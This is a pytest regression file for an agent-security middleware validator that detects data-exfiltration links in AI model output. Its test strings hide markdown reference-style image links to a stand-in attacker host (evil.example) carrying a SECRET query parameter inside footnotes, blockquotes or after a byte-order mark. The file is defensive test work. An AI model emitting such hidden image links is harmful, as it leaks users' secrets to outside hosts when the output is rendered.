"""Regressions for the round-15 middleware detection review: a link reference definition inside
a GFM footnote definition (a block container whose definitions are global in cmark-gfm,
micromark and markdown-it-footnote), and one after a leading BOM, which cmark and micromark
strip before block parsing."""

from __future__ import annotations

import pytest

from agentsec.middleware.validators import ExfilLinkValidator, OutputGuard

_HIDDEN = [
    "Answer.[^1]\n\n[^1]: [r]: //evil.example/x?d=SECRET\n\n![a][r]",
    "Answer.[^1]\n\n[^1]:\n    [r]: //evil.example/x?d=SECRET\n\n![a][r]",
    "[^1]: > [r]: //evil.example/x?d=SECRET\n\n![a][r]",
    "[^n]:\r    [r]: <//evil.example/x?d=SECRET>\r\r![a][r]",
    "\ufeff[r]: //evil.example/x?d=SECRET\n\n![a][r]",
    "\ufeff> [r]: //evil.example/x?d=SECRET\n\n![a][r]",
]


@pytest.mark.parametrize("text", _HIDDEN)
def test_hidden_reference_definition_is_seen(text: str) -> None:
    assert ExfilLinkValidator().check(text)
    result = OutputGuard.default().process(text)
    assert not result.allowed or "SECRET" not in result.text, result


def test_footnote_label_is_still_read_as_a_link_label() -> None:
    # Without the footnote extension "[^1]: //x" is a plain definition with label "^1".
    assert ExfilLinkValidator().check("[^1]: //evil.example/x?d=SECRET\n\n![a][^1]")
